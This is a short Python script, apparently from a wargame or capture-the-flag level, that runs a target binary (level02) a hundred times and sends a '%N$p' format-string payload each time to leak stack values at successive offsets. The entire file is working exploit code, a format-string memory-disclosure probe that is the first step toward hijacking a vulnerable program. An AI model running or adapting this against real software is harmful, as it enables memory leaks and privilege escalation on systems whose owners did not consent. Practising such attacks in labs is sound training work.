import subprocess

for i in range(1, 101):
    payload = "%{}$p".format(i)
    proc = subprocess.Popen(
        ["/home/users/level02/level02"],
        stdin=subprocess.PIPE,
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE
    )
    stdout, stderr = proc.communicate("{}\nABCD\n".format(payload))
    print("[{}] {}".format(i, stdout.strip()))